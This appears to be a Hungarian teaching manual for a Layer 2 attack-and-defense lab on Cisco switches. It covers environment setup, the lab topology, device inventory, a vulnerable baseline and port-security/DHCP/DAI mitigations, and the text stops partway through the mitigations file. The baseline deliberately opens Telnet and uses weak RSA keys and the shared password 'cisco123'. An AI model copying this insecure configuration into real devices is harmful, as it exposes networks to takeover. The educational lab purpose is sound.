# SRWE Modul 10–11 — Layer 2 támadás/védelem labor

## A teljes labor egy könyvben: a környezet felállításától a 12 támadás végigjátszásáig

*Egyetlen, lépésről lépésre követhető kézikönyv. Feltételezzük, hogy még soha nem használtál Pythont. A munkakörnyezet a **Visual Studio Code (VSCode)**. Minden parancs közvetlenül másolható.*

> **Biztonsági megkötés — olvasd el, mielőtt bármit futtatsz!**\
> Ez a labor **kizárólag izolált, oktatási célú hálózaton** futtatható. A támadó szkriptek **valódi** Layer 2/3 támadásokat hajtanak végre. Éles, otthoni, iskolai vagy munkahelyi hálózaton futtatni őket **tilos és jogszabályba ütközhet**. Mindig saját, elkülönített laboreszközökön (vagy emulátorban: GNS3 / EVE-NG / Cisco CML) dolgozz.

------------------------------------------------------------------------

## Tartalomjegyzék

**I. RÉSZ — Mi ez és hogyan épül fel**

1.  A labor egy percben
2.  A 12 támadás és a hozzájuk tartozó védelem
3.  Melyik fájl mire való
4.  A három szerep és a gépeik

**II. RÉSZ — A környezet felállítása nulláról**\
5. Mi az a Python, a terminál, a venv — röviden\
6. A VSCode telepítése\
7. A Python telepítése (Windows / macOS / Linux)\
8. A projektmappa létrehozása VSCode-ban\
9. A virtuális környezet (venv) létrehozása és aktiválása\
10. A szükséges csomagok telepítése\
11. VSCode-beállítások: interpreter és terminál

**III. RÉSZ — A hálózat és a fájlok**\
12. Topológia és címzés\
13. A projekt fájlszerkezete\
14. `inventory.yml`\
15. `configs/baseline.yml`\
16. `configs/mitigations.yml`\
16/b. `configs/reset.yml` (fázisonkénti előkészítés)\
17. `push_config.py`\
18. `verify.py`\
19. A 12 támadó szkript (`attacker/`)

**IV. RÉSZ — A labor végigjátszása lépésről lépésre**\
20. Előkészítés: az eszközök elérhetővé tétele\
21. 0. lépés — a sebezhető baseline feltöltése\
22. 1–12. fázis — támadás → megfigyelés → védelem → újratámadás\
23. Kritikus sorrend és fázisközi figyelmeztetések

**V. RÉSZ — Lezárás**\
24. A beállítások ellenőrzése (`verify.py`)\
25. Reflexió (adatvédelmi lap)\
26. Visszaállítás a következő csoportnak\
27. Hibakeresési gyorslista\
28. Hogyan tovább — bővítés (13–16. fázis)

------------------------------------------------------------------------

# I. RÉSZ — Mi ez és hogyan épül fel

## 1. A labor egy percben

Egy kis Cisco-hálózaton **12 különböző Layer 2 (adatkapcsolati rétegbeli) támadást** játszol végig. Minden támadásnál ugyanaz a ritmus:

> **(1) Támadás** → **(2) Megfigyelés** (mit okozott) → **(3) Védelem feltöltése** → **(4) Újratámadás** (most már elhiúsul)

A támadásokat kész Python-szkriptek hajtják végre — **neked nem kell programoznod**, csak futtatni őket a könyvben megadott parancsokkal. A védelmeket sem kézzel gépeled be az eszközökre: egy YAML-fájlban már le vannak írva, és egyetlen parancs feltölti őket.

A labor végén egy ellenőrző szkript (`verify.py`) **ellenőrzi**, hogy minden védelem a helyén van-e.

**A nagy tanulság:** a modern titkosítás (HTTPS, DoH, DNSSEC) sem véd, ha a switch-szintű (Layer 2) alap nincs megerősítve. Ezt a labor végén a reflexiós lap dolgozza fel.

## 2. A 12 támadás és a hozzájuk tartozó védelem

| \# | Támadás | Mit csinál (nagyon röviden) | Védelem |
|-----------------|-----------------|-----------------------|-----------------|
| 1 | MAC flood (CAM overflow) | Teleszemeteli a switch MAC-tábláját → a switch mindenkinek mindent továbbít | Port Security |
| 2 | MAC spoofing | Ellopja egy legit gép MAC-címét | Port Security (sticky) |
| 3 | DHCP starvation | Elfogyasztja az összes kiosztható IP-címet (DoS) | DHCP Snooping (+ rate limit) |
| 4 | DHCP spoofing (rogue DHCP) | Hamis DHCP-szerver → ő lesz a gateway/DNS (MITM) | DHCP Snooping (trust) |
| 5 | ARP poisoning | Hamis ARP-válaszokkal a forgalom közé ékelődik (MITM) | Dynamic ARP Inspection (DAI) |
| 6 | STP root takeover | A támadó lesz a "fő" switch → átfolyik rajta a forgalom | BPDU Guard + Root Guard |
| 7 | VLAN hopping (DTP) | Trunkká alakít egy sima portot → több VLAN-t lát | DTP tiltása, fix access portok |
| 8 | CDP recon + nyílt Telnet | Lehallgatja az eszközinfót, kihasználja a titkosítatlan Telnetet | Switch hardening (SSHv2, no CDP) |
| 9 | 802.1Q double-tagging | Dupla VLAN-címkével idegen VLAN-ba juttat keretet | Dedikált natív VLAN + pruning |
| 10 | IP spoofing | Hamis forrás-IP-vel küld csomagot | IP Source Guard |
| 11 | LLDP recon | Lehallgatja/hamisítja a szomszéd-felderítő üzeneteket | LLDP tiltása user-portokon |
| 12 | ICMP redirect (gateway MITM) | Hamis útvonalat tol az áldozatnak | `no ip redirects` a routeren |

## 3. Melyik fájl mire való

A labor néhány fájlból áll. Ezek **már a repóban vannak** (nem kell létrehoznod őket) — a III. rész bemutatja, melyik mire való, és a teljes tartalmukat is tartalmazza referenciaként.

| Fájl | Mire való |
|-------------------|-----------------------------------------------------|
| `inventory.yml` | A három hálózati eszköz (S1, S2 switch, R1 router) IP-címe és bejelentkezési adatai. Minden feltöltő/ellenőrző parancs ebből dolgozik. |
| `configs/baseline.yml` | A **sebezhető kiinduló állapot**: minden védelem KI van kapcsolva, de az eszközök elérhetők (és a Telnet szándékosan nyitva, hogy a 8. fázis bemutatható legyen). |
| `configs/mitigations.yml` | A **10 védelmi szekció** leírása (a 12 fázishoz rendelve). Szekciónként feltölthető. |
| `push_config.py` | Ez tölti fel a YAML-ben leírt konfigurációt az eszközökre (a `netmiko` Python-csomaggal). |
| `verify.py` | **30 ellenőrzést** futtat: megnézi, aktív-e minden védelem, és felsorolja, melyik beállítás van/nincs a helyén. Nem ad jegyet és nem pontoz. |
| `attacker/` (12 db `.py`) | A 12 támadó szkript. Mindegyiket **rendszergazdai (root) joggal** kell futtatni. |

## 4. A három szerep és a gépeik

A laborban három "szereplő" van. Ezek lehetnek külön fizikai gépek vagy külön virtuális gépek (VM-ek):

| Szerep | Gép | Mit csinál | Mi kell rá |
|------------------|------------------|--------------------|------------------|
| **Üzemeltető / admin** | PC-A | Feltölti a konfigot és ellenőriz (`push_config.py`, `verify.py`) | Python + `netmiko`, `pyyaml` |
| **Támadó** | ATTACKER | Futtatja a támadó szkripteket | Python + `scapy`, root/rendszergazda jog; Windowson **Npcap**, macOS-en **libpcap** |
| **Áldozat / megfigyelő** | PC-V (és PC-W a 9. fázishoz) | A forgalmat figyeli: `tcpdump` vagy Wireshark | Linux / macOS + `tcpdump`, **vagy** Windows / macOS + Wireshark |

> **Melyik gépen dolgozol a könyv szerint?** A II. rész (környezet) elsősorban a **PC-A (admin)** és az **ATTACKER** gépre vonatkozik, mert ezeken futnak a Python-szkriptek. Mindkettőn ugyanígy állítod be a Python-környezetet; csak a telepítendő csomag más (admin: `netmiko pyyaml`, támadó: `scapy`).

------------------------------------------------------------------------

# II. RÉSZ — A környezet felállítása nulláról

> Ezt a részt akkor is végig tudod csinálni, ha még **soha** nem használtál Pythont vagy terminált. Minden lépésnél leírjuk, mit írj be és mit kell látnod.

## 5. Mi az a Python, a terminál, a venv — röviden

- **Python**: egy programozási nyelv. A labor szkriptjei Pythonban készültek. Ahhoz, hogy lefuttasd őket, telepítened kell a Python **értelmezőt** (a programot, ami futtatja a `.py` fájlokat).
- **Terminál (parancssor)**: egy szöveges ablak, ahova parancsokat gépelsz. A VSCode-ban van beépített terminál — ezt fogjuk használni, nem kell külön programot nyitni.
- **venv (virtuális környezet)**: egy **külön doboz** a projekted számára, amibe a Python-csomagokat (pl. `scapy`) telepíted. Így a labor csomagjai nem keverednek a géped többi Python-projektjével, és bármikor törölhető/újraépíthető. **Mindig venv-ben dolgozz** — ez a bevett gyakorlat.

> **Egy mondatban:** telepíted a Pythont → létrehozol egy venv "dobozt" → abba telepíted a csomagokat → onnan futtatod a szkripteket.

## 6. A VSCode telepítése

1.  Nyisd meg a böngésződben: [**https://code.visualstudio.com**](https://code.visualstudio.com)
2.  Kattints a nagy **Download** gombra (a géped rendszerét automatikusan felismeri).
3.  Telepítsd a letöltött fájlt (Windows: `.exe`, macOS: `.dmg` → húzd az Applications mappába, Linux: `.deb`/`.rpm`).
4.  Indítsd el a VSCode-ot.
5.  Telepítsd a **Python bővítményt**:

- Bal oldalon kattints a **Extensions** ikonra (négy kocka), vagy nyomd: `Ctrl+Shift+X` (macOS: `Cmd+Shift+X`).
- A keresőbe írd: `Python`.
- A **Microsoft** által kiadott "Python" bővítménynél kattints **Install**.

## 7. A Python telepítése

> Ellenőrizd először, hátha már fenn van. Nyisd meg a VSCode-ban a terminált: felső menü → **Terminal → New Terminal** (vagy `` Ctrl+` `` / macOS: `` Cmd+` ``). Majd írd be:

``` bash
python --version
```

Ha valami ilyet ír ki — `Python 3.10.x` (bármi 3.8 felett jó) —, **ugorhatsz a 8. fejezetre**. Ha "command not found" vagy hasonló hibát kapsz, telepítsd a rendszered szerint:

### Windows

1.  Böngészőben: [**https://www.python.org/downloads/**](https://www.python.org/downloads/) → **Download Python 3.x**.
2.  Indítsd a telepítőt, és **nagyon fontos**: pipáld be alul az **"Add python.exe to PATH"** jelölőnégyzetet, mielőtt a telepítésre kattintasz.
3.  Kattints **Install Now**, majd a végén **Close**.
4.  Zárd be és nyisd újra a VSCode-ot (hogy észlelje a Pythont).
5.  Ellenőrzés a terminálban:

``` bash
python --version
```

> **Ha a `python` megnyitja a Microsoft Store-t** (ez előfordul, ha a telepítőben nem pipáltad be az „Add python.exe to PATH"-t): telepítsd újra a Pythont bepipált PATH-opcióval, vagy írd ideiglenesen a `py` indítót (`py --version`). A venv aktiválása után (9. fejezet) a `python` mindenképp működik.

### macOS

A legegyszerűbb a Homebrew nevű csomagkezelővel. A terminálban:

``` bash
# 1) Homebrew telepítése (ha még nincs):
/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"
# 2) Python telepítése:
brew install python
# 3) Ellenőrzés (a venv aktiválása után a python a projekt Pythonját használja):
python --version
```

### Linux (Ubuntu/Debian)

``` bash
sudo apt update
# A python-is-python3 adja a 'python' parancsot (Ubuntu/Debianon alapból csak 'python3' van)
sudo apt install -y python3 python3-pip python3-venv python-is-python3
python --version
```

> **Megjegyzés a parancsnevekről.** A könyv **mindenhol a `python` parancsot használja**, mert ez mindhárom rendszeren (Windows, macOS, Linux) működik — Windowson a hivatalos telepítővel (PATH-ba téve), macOS-en a Homebrew/python.org Pythonnal, Linuxon pedig a fenti `python-is-python3` csomaggal. A `pip` is egységesen `pip`. **Fontos:** a venv aktiválása (9. fejezet) után a `.venv`-en belül a `python` és a `pip` **mindig** a projekt Pythonját használja, operációs rendszertől függetlenül — innentől semmilyen eltérés nincs.
>
> - **Windows-tipp:** ha a `python` megnyitja a Microsoft Store-t (hiányzó PATH miatt), telepítsd újra a Pythont bepipált „Add python.exe to PATH" opcióval; átmenetileg a `py` indító is jó (`py -m venv .venv`).
> - **Linux-tipp:** ha nem telepíthetted a `python-is-python3` csomagot, a venv **létrehozásakor** egyszer írj `python3 -m venv .venv`-et — az aktiválás után már a `python` is működik.

## 8. A projektmappa létrehozása VSCode-ban

1.  A VSCode-ban: **File → Open Folder…**
2.  Hozz létre egy új mappát a gépeden (pl. a dokumentumok közt) **`srwe-lab`** néven, és nyisd meg.

- *Tipp:* ha a repóból dolgozol, egyszerűen nyisd meg a klónozott `srwe-lab-10-11` mappát — a fájlok már benne vannak.

1.  Mostantól a VSCode bal oldali sávjában (**Explorer**, `Ctrl+Shift+E`) látod a mappa tartalmát, és ide hozod létre a fájlokat.

> **Új fájl létrehozása VSCode-ban:** az Explorer sávban vidd az egeret a mappanévre → kattints az **új fájl** ikonra (lap +) → írd be a fájl nevét (pl. `inventory.yml`) → Enter → a jobb oldali szerkesztőbe bemásolod a tartalmat → mentés `Ctrl+S`.

## 9. A virtuális környezet (venv) létrehozása és aktiválása

Nyisd meg a beépített terminált (**Terminal → New Terminal**). Győződj meg róla, hogy a `srwe-lab` mappában vagy (a terminál sor elején látnod kell a mappa nevét).

**1) Hozd létre a venv-et** (ez egy `.venv` nevű "dobozt" készít a projektben):

``` bash
python -m venv .venv
```

**2) Aktiváld a venv-et** — a rendszered szerint:

- **Windows (PowerShell, a VSCode alap terminálja):**

  ``` powershell
  .venv\Scripts\Activate.ps1
  ```

  > Ha hibát ír, hogy a szkriptfuttatás tiltva van, egyszer futtasd ezt, majd próbáld újra az aktiválást:
  >
  > ``` powershell
  > Set-ExecutionPolicy -Scope CurrentUser -ExecutionPolicy RemoteSigned
  > ```

- **Windows (ha Command Prompt / cmd terminált használsz):**

  ``` bat
  .venv\Scripts\activate.bat
  ```

- **macOS / Linux:**

  ``` bash
  source .venv/bin/activate
  ```

**Sikeres aktiválás jele:** a terminál sor elején megjelenik `(.venv)`. Innentől minden `pip install` ebbe a dobozba telepít, és minden `python` ezt a Pythont használja.

> **Később, új terminál nyitásakor** mindig aktiváld újra a venv-et a fenti 2) paranccsal. Kilépni belőle a `deactivate` paranccsal tudsz.

## 10. A szükséges csomagok telepítése

A `requirements.txt` **már a repóban van**, ezért nem kell létrehoznod — csak futtasd a telepítő parancsot.

**1. opció (ajánlott) — telepítés a `requirements.txt`-ből egyetlen paranccsal.** Győződj meg róla, hogy aktív a venv (látszik a `(.venv)` jel), és a projekt gyökerében vagy, majd:

``` bash
python -m pip install --upgrade pip
pip install -r requirements.txt
```

Ez egyszerre telepíti mind a három csomagot (`netmiko`, `pyyaml`, `scapy`), így ugyanaz a parancs működik az admin és a támadó gépen is.

**2. opció — gépenként külön, kézzel** (ha nem a `requirements.txt`-et használod):

``` bash
# Az admin gépen (PC-A):
pip install netmiko pyyaml
# A támadó gépen (ATTACKER):
pip install scapy
```

**Ellenőrzés, hogy a csomagok fent vannak:**

``` bash
pip list
```

A listában látnod kell a `netmiko`, `PyYAML`, illetve `scapy` sorokat.

> **Fontos a támadó szkriptekről:** ezeket **root/rendszergazda joggal** kell futtatni, mert a scapy közvetlenül a hálózati kártyához fér hozzá. A három platform előfeltétele:
>
> | Platform | Jog | Raw-socket driver | Interfésznév példa |
> |---|---|---|---|
> | Linux | `sudo` (vagy `CAP_NET_RAW`) | alapból van | `eth0` |
> | macOS | `sudo` | `brew install libpcap` | `en0` |
> | Windows | emelt szintű PowerShell / CMD | **Npcap** (WinPcap API-kompatibilis mód) | `Ethernet` |
>
> A `sudo` alapból **kilép a venv-ből**, ezért Linux/macOS-en a venv Pythonjának teljes útjával indítsd a szkriptet; Windowson emelt szintű terminálban a `.venv\Scripts\python.exe`-t használd. Erről a IV. részben (22. fejezet) külön szólunk. Az interfésznév nem kötött: ha nem adod meg, a szkript az első nem-loopback kártyát választja.

## 11. VSCode-beállítások: interpreter és terminál

1.  **Válaszd ki a venv Pythont interpreterként**, hogy a VSCode is ezt használja:

- Nyomd: `Ctrl+Shift+P` (macOS: `Cmd+Shift+P`) → írd: **Python: Select Interpreter** → Enter.
- A listából válaszd azt, amelyik a projekted `.venv` mappájára mutat (általában `('.venv': venv)` felirattal).

1.  **Ettől kezdve** ha a VSCode-ban új terminált nyitsz, az gyakran **automatikusan aktiválja** a venv-et (látod a `(.venv)` jelet). Ha mégsem, aktiváld kézzel a 9. fejezet 2) parancsával.
2.  **A szkripteket kétféleképp futtathatod:**

- A terminálban beírt paranccsal (ezt használja a könyv végig), pl. `python push_config.py ...`
- VAGY a megnyitott `.py` fájl jobb felső sarkában a ▷ (Run) gombbal — de a labor parancsai argumentumokat várnak, ezért a **terminálos futtatás az ajánlott**.

> ✅ **Ellenőrző pont a II. rész végén.** Mielőtt továbbmész, teljesülnie kell:
>
> - `python --version` kiír egy 3.8+ verziót,
> - a terminál elején ott a `(.venv)` jel,
> - a `pip list` mutatja a szükséges csomagokat.
>
> Ha mindhárom igaz, a környezet kész — jöhet a hálózat és a fájlok.

------------------------------------------------------------------------

# III. RÉSZ — A hálózat és a fájlok

> **Minden labor-fájl már a repóban van** — ha a repóból dolgozol (klónozás vagy letöltés), **semmit sem kell kézzel létrehoznod**, a fájlok készen állnak. Ebben a részben megismered a topológiát, és végigveszed, melyik fájl mit tartalmaz. A teljes tartalom itt is megvan referenciaként (és ha mégis nulláról építenéd fel kézzel, bemásolhatod a VSCode-ban — lásd a 8. fejezet "Új fájl létrehozása" tippjét).

## 12. Topológia és címzés

``` mermaid
graph TD
    subgraph VLAN99["Menedzsment &middot; VLAN 99 &middot; 10.0.99.0/8"]
        PCA["PC-A: admin / netmiko<br/>NIC 10.0.99.10"]
    end
    subgraph VLAN10["User &middot; VLAN 10 &middot; 172.16.10.0/24"]
        PCV["PC-V: áldozat<br/>NIC DHCP .11-.254"]
        ATK["ATTACKER: támadó<br/>scapy, root"]
    end
    subgraph VLAN20["Test &middot; VLAN 20 &middot; 172.16.20.0/24"]
        PCW["PC-W: double-tag cél<br/>NIC 172.16.20.0/24"]
    end
    R1["R1: router-on-a-stick + DHCP<br/>Gi0/1.10 172.16.10.1<br/>Gi0/1.20 172.16.20.1<br/>Gi0/1.99 10.0.99.254 mgmt GW"]
    S1["S1 switch<br/>SVI VLAN99 10.0.99.1"]
    S2["S2 switch<br/>SVI VLAN99 10.0.99.2"]
    R1 ===|"Gi0/1 trunk VLAN 10,20,99"| S1
    S1 ===|"Fa0/24 trunk VLAN 10,20,99"| S2
    PCV ---|"S1 Fa0/1 access VLAN 10"| S1
    PCA ---|"S1 Fa0/2 access VLAN 99"| S1
    ATK ---|"S1 Fa0/3 access VLAN 10"| S1
    PCW ---|"S2 Fa0/1 access VLAN 20"| S2
```

> Az ábra **Mermaid** formátumú, ezért a GitHubon és a legtöbb Markdown-nézegetőben (VSCode Markdown-előnézet Mermaid-támogatással, Obsidian, GitLab) **renderelt ábraként** jelenik meg. A `===` a trunk-kapcsolat (VLAN 10, 20, 99), a sima vonal pedig az access-port. R1 **router-on-a-stick** módban, egyetlen `Gi0/1` trunkön keresztül látja el az összes VLAN átjárószerepét (a menedzsment VLAN 99-et is).

### Interfészek és IP-címzés

| Eszköz | Interfész | VLAN / típus | IP-cím | Szerep |
|---------------|---------------|---------------|---------------|---------------|
| **R1** | Gi0/1 | trunk (szülő) | — (nincs IP) | Router-on-a-stick trunk S1 felé |
| **R1** | Gi0/1.10 | VLAN 10 (dot1Q) | `172.16.10.1/24` | VLAN 10 átjáró + DHCP-kiszolgáló |
| **R1** | Gi0/1.20 | VLAN 20 (dot1Q) | `172.16.20.1/24` | VLAN 20 átjáró |
| **R1** | Gi0/1.99 | VLAN 99 (dot1Q) | `10.0.99.254/8` | VLAN 99 átjáró = a switchek default-gateway-e (menedzsment) |
| **S1** | SVI VLAN 99 | VLAN 99 | `10.0.99.1/8` | S1 menedzsment-IP (SSH / netmiko) |
| **S1** | Fa0/1 | VLAN 10 (access) | — | PC-V (áldozat) |
| **S1** | Fa0/2 | VLAN 99 (access) | — | PC-A (admin / netmiko) |
| **S1** | Fa0/3 | VLAN 10 (access) | — | ATTACKER (támadó) |
| **S1** | Fa0/24 | trunk | — | Trunk S2 felé (VLAN 10,20,99) |
| **S2** | SVI VLAN 99 | VLAN 99 | `10.0.99.2/8` | S2 menedzsment-IP (SSH / netmiko) |
| **S2** | Fa0/1 | VLAN 20 (access) | — | PC-W (double-tagging cél) |
| **S2** | Fa0/24 | trunk | — | Trunk S1 felé (VLAN 10,20,99) |
| **PC-A** | NIC | VLAN 99 | `10.0.99.10/8` (statikus) | Admin gép, netmiko-t futtat |
| **PC-V** | NIC | VLAN 10 | `172.16.10.0/24` (DHCP, `.11`–`.254`) | Áldozat |
| **ATTACKER** | NIC | VLAN 10 | `172.16.10.0/24` | Támadó (scapy, root) |
| **PC-W** | NIC | VLAN 20 | `172.16.20.0/24` | Double-tagging cél (9. fázis) |

### VLAN-összefoglaló

| VLAN   | Szerep                  | Alhálózat       | Átjáró                      |
|------------------|------------------|------------------|--------------------|
| **10** | User (áldozat + támadó) | `172.16.10.0/24` | `172.16.10.1` (R1 Gi0/1.10)  |
| **20** | Test (double-tag cél)   | `172.16.20.0/24` | `172.16.20.1` (R1 Gi0/1.20)  |
| **99** | Menedzsment             | `10.0.99.0/8`  | `10.0.99.254` (R1 Gi0/1.99) |

> **DHCP:** a VLAN 10 pool (`USERS`) a `172.16.10.0/24` hálózatot osztja; a `172.16.10.1`–`172.16.10.10` tartomány kizárva (statikus/átjáró), így a PC-V a `.11`-től felfelé kap címet.

**Gépkövetelmények (emlékeztető):**

- **PC-A (admin):** `python`, `pip install netmiko pyyaml`
- **ATTACKER (támadó):** `python`, `pip install scapy`, root/rendszergazda jog (raw socket). Windows: **Npcap** telepítése WinPcap API-kompatibilis módban; macOS: `brew install libpcap`; Linux: root vagy `CAP_NET_RAW`.
- **PC-V / PC-W (áldozat / megfigyelő):** **Linux / macOS** (`tcpdump`) vagy **Windows / macOS** (Wireshark) — a forgalomfigyeléshez bármelyik jó. A megfigyelő parancsok platformonkénti változatait a IV. részben adjuk meg.

> **Emulációban is megy:** GNS3 / EVE-NG / Cisco CML a switchekhez és R1-hez, a PC-khez Linux vagy Windows VM-ek. A scapy Layer 2-támadásaihoz a virtuális switch portoknak **promiscuous / trunk-áteresztő** módban kell lenniük, különben a keretek nem jutnak át.

## 13. A projekt fájlszerkezete

A repó ezt a szerkezetet tartalmazza (a `.venv`-et a II. részben te hozod létre, minden más **már a repóban van**):

```text
srwe-lab/
├── .venv/                      # a virtuális környezet (II. rész)
├── requirements.txt            # a csomaglista (II. rész)
├── inventory.yml               # 14. fejezet
├── configs/
│   ├── baseline.yml            # 15. fejezet
│   └── mitigations.yml         # 16. fejezet
├── push_config.py              # 17. fejezet
├── verify.py                   # 18. fejezet (már a repóban van)
└── attacker/                   # 19. fejezet — 12 támadó szkript
    ├── mac_flood.py            # 1
    ├── mac_spoof.py            # 2
    ├── dhcp_starve.py          # 3
    ├── rogue_dhcp.py           # 4
    ├── arp_spoof.py            # 5
    ├── stp_takeover.py         # 6
    ├── vlan_hop_recon.py       # 7
    ├── cdp_telnet_recon.py     # 8
    ├── vlan_double_tag.py      # 9
    ├── ip_spoof.py             # 10
    ├── lldp_recon.py           # 11
    └── icmp_redirect.py        # 12
```

> **Megjegyzés:** a `configs/` és az `attacker/` mappa a bennük lévő fájlokkal együtt **már a repóban van**. Csak akkor kell kézzel létrehoznod őket (Explorer sáv → **új mappa** ikon), ha nulláról, repó nélkül építed fel a projektet.

## 14. `inventory.yml`

A három eszköz elérési adatai. A fájl **a repóban van**.

``` yaml
devices:
  S1:
    device_type: cisco_ios
    host: 10.0.99.1
    username: admin
    password: "cisco123"
    secret: "cisco123"
  S2:
    device_type: cisco_ios
    host: 10.0.99.2
    username: admin
    password: "cisco123"
    secret: "cisco123"
  R1:
    device_type: cisco_ios
    host: 10.0.99.254
    username: admin
    password: "cisco123"
    secret: "cisco123"

management_vlan: 99
user_vlan: 10
test_vlan: 20
user_subnet: 172.16.10.0/24
legit_gateway: 172.16.10.1
legit_dhcp: 172.16.10.1
```

## 15. `configs/baseline.yml` — kiinduló, sebezhető állapot

**Kettős cél:** (a) minden védelem KI van kapcsolva, hogy a támadások láthatók legyenek; (b) az eszközök elérhetők, és a vty-sorokon **Telnet is nyitva** van, hogy a 8. fázis (CDP + Telnet-próba) demonstrálható legyen.

**Fontos formázási szabály:** mivel a feltöltő (`push_config.py`) nem szúr be automatikus `exit`-et, a konténerparancsok (`vlan`, `interface`, `line`) blokkjait **explicit `exit` sor zárja**.

``` yaml
S1:
  global:
    - hostname S1
    - vlan 1
    - exit
    - vlan 10
    - exit
    - vlan 20
    - exit
    - vlan 99
    - exit
    - vlan 999
    - name NATIVE_BLACKHOLE
    - exit
    - interface vlan 99
    - ip address 10.0.99.1 255.0.0.0
    - no shutdown
    - exit
    - ip default-gateway 10.0.99.254
    - ip domain-name lab.local
    # A 11. fázishoz kell, hogy legyen valódi LLDPDU a user-portokon.
    - lldp run
    - crypto key generate rsa modulus 1024
    - enable secret cisco123
    - username admin privilege 15 secret cisco123
    - line vty 0 4
    - transport input telnet ssh
    - password ciscotelnet
    - login local
    - exec-timeout 5 0
    - exit
    - ip http server
    # NINCS: port-security, snooping, DAI, guard-ok, IPSG, LLDP-tiltás,
    #        no cdp run, no ip redirects — ezek hiánya a sebezhetőség
  interfaces:
    GigabitEthernet0/1:
      - switchport mode trunk
      # A router felé a natív VLAN 1 marad; a 9. fázis double-taggingje
      # az S1 <-> S2 Fa0/24 trunkon megy át (ott a natív VLAN 10).
      - switchport trunk allowed vlan 1,10,20,99
    FastEthernet0/1:
      - switchport mode access
      - switchport access vlan 10
      - spanning-tree portfast
    FastEthernet0/2:
      - switchport mode access
      - switchport access vlan 99
    FastEthernet0/3:
      - switchport mode access
      - switchport access vlan 10
      - spanning-tree portfast
    FastEthernet0/24:
      - switchport mode trunk
      # A támadó access VLAN-ja (10) = a trunk natív VLAN-ja: double-tagging kell.
      - switchport trunk native vlan 10
      - switchport trunk allowed vlan 1,10,20,99

S2:
  global:
    - hostname S2
    - vlan 1
    - exit
    - vlan 10
    - exit
    - vlan 20
    - exit
    - vlan 99
    - exit
    - vlan 999
    - name NATIVE_BLACKHOLE
    - exit
    - interface vlan 99
    - ip address 10.0.99.2 255.0.0.0
    - no shutdown
    - exit
    - ip default-gateway 10.0.99.254
    - ip domain-name lab.local
    # A 11. fázishoz kell, hogy legyen valódi LLDPDU a user-portokon.
    - lldp run
    - crypto key generate rsa modulus 1024
    - enable secret cisco123
    - username admin privilege 15 secret cisco123
    - line vty 0 4
    - transport input telnet ssh
    - password ciscotelnet
    - login local
    - exec-timeout 5 0
    - exit
  interfaces:
    FastEthernet0/1:
      - switchport mode access
      - switchport access vlan 20
    FastEthernet0/24:
      - switchport mode trunk
      # A támadó access VLAN-ja (10) = a trunk natív VLAN-ja: double-tagging kell.
      - switchport trunk native vlan 10
      - switchport trunk allowed vlan 1,10,20,99

R1:
  global:
    - hostname R1
    # Az R1-nek is önellátónak kell lennie: SSH/Telnet elérhetőség friss
    # eszközön is, kézi konzol-blokk nélkül (lásd a verify.py R1-checkjeit).
    - ip domain-name lab.local
    - crypto key generate rsa modulus 1024
    - enable secret cisco123
    - username admin privilege 15 secret cisco123
    - line vty 0 4
    - transport input telnet ssh
    - password ciscotelnet
    - login local
    - exec-timeout 5 0
    - exit
    # Router-on-a-stick: R1 egyetlen trunk-kapcsolaton (Gi0/1) éri el az összes VLAN-t.
    # A VLAN 99 (menedzsment) átjárója a Gi0/1.99 .254-en — ez a switchek default-gateway-e.
    - interface GigabitEthernet0/1
    - no shutdown
    - exit
    - interface GigabitEthernet0/1.10
    - encapsulation dot1Q 10
    - ip address 172.16.10.1 255.255.255.0
    - exit
    - interface GigabitEthernet0/1.20
    - encapsulation dot1Q 20
    - ip address 172.16.20.1 255.255.255.0
    - exit
    - interface GigabitEthernet0/1.99
    - encapsulation dot1Q 99
    - ip address 10.0.99.254 255.0.0.0
    - exit
    # NINCS 'no ip redirects' — az ICMP-redirect támadás (12. fázis) miatt
  dhcp_pool:
    - ip dhcp excluded-address 172.16.10.1 172.16.10.10
    - ip dhcp pool USERS
    - network 172.16.10.0 255.255.255.0
    - default-router 172.16.10.1
    - dns-server 172.16.10.1
    - exit
```

## 16. `configs/mitigations.yml` — védelmek szekciónként

Használat: `python push_config.py inventory.yml configs/mitigations.yml <szekció>`\
A szekciók **sorrendje számít** — lásd a 23. fejezet függőségi megjegyzéseit.

``` yaml
# ------------------------------------------------------------------
# 1-2. MAC flooding + MAC spoofing -> PORT SECURITY
# ------------------------------------------------------------------
port-security:
  S1:
    interfaces:
      FastEthernet0/1:
        - switchport port-security
        - switchport port-security maximum 2
        - switchport port-security mac-address sticky
        - switchport port-security violation restrict
      FastEthernet0/3:                              # ATTACKER portja
        - switchport port-security
        - switchport port-security maximum 1
        - switchport port-security violation shutdown
    post:
      - show port-security interface fa0/1
      - show port-security interface fa0/3
  S2:
    interfaces:
      FastEthernet0/1:
        - switchport port-security
        - switchport port-security maximum 2
        - switchport port-security mac-address sticky
        - switchport port-security violation restrict

# ------------------------------------------------------------------
# 3-4. DHCP starvation + spoofing -> DHCP SNOOPING
# ------------------------------------------------------------------
dhcp-snooping:
  S1:
    global:
      - ip dhcp snooping
      - ip dhcp snooping vlan 10
      - no ip dhcp snooping information option   # router-on-a-stick kompatibilitás
    interfaces:
      GigabitEthernet0/1:                         # DHCP szerver (R1) felé — TRUSTED
        - ip dhcp snooping trust
      FastEthernet0/24:                           # S2 felé — TRUSTED
        - ip dhcp snooping trust
      FastEthernet0/3:                            # ATTACKER — untrusted + rate limit
        - ip dhcp snooping limit rate 5
    post:
      - show ip dhcp snooping
      - show ip dhcp snooping binding
  S2:
    global:
      - ip dhcp snooping
      - ip dhcp snooping vlan 10
      - no ip dhcp snooping information option
    interfaces:
      FastEthernet0/24:
        - ip dhcp snooping trust
    post:
      - show ip dhcp snooping

# ------------------------------------------------------------------
# 5. ARP poisoning -> DYNAMIC ARP INSPECTION
# ------------------------------------------------------------------
dai:
  S1:
    global:
      - ip arp inspection vlan 10
    interfaces:
      FastEthernet0/24:                           # trunk S2 felé — trust
        - ip arp inspection trust
      GigabitEthernet0/1:                         # trunk R1 felé — trust
        - ip arp inspection trust
      FastEthernet0/1:
        - ip arp inspection limit rate 15
      FastEthernet0/3:
        - ip arp inspection limit rate 15
    post:
      - show ip arp inspection interfaces
      - show ip arp inspection statistics vlan 10
  S2:
    global:
      - ip arp inspection vlan 10
    interfaces:
      FastEthernet0/24:
        - ip arp inspection trust
    post:
      - show ip arp inspection interfaces

# ------------------------------------------------------------------
# 6. STP manipuláció -> BPDU GUARD + ROOT GUARD
# ------------------------------------------------------------------
stp-guard:
  S1:
    global:
      - spanning-tree vlan 10 root primary
    interfaces:
      FastEthernet0/1:
        - spanning-tree bpduguard enable
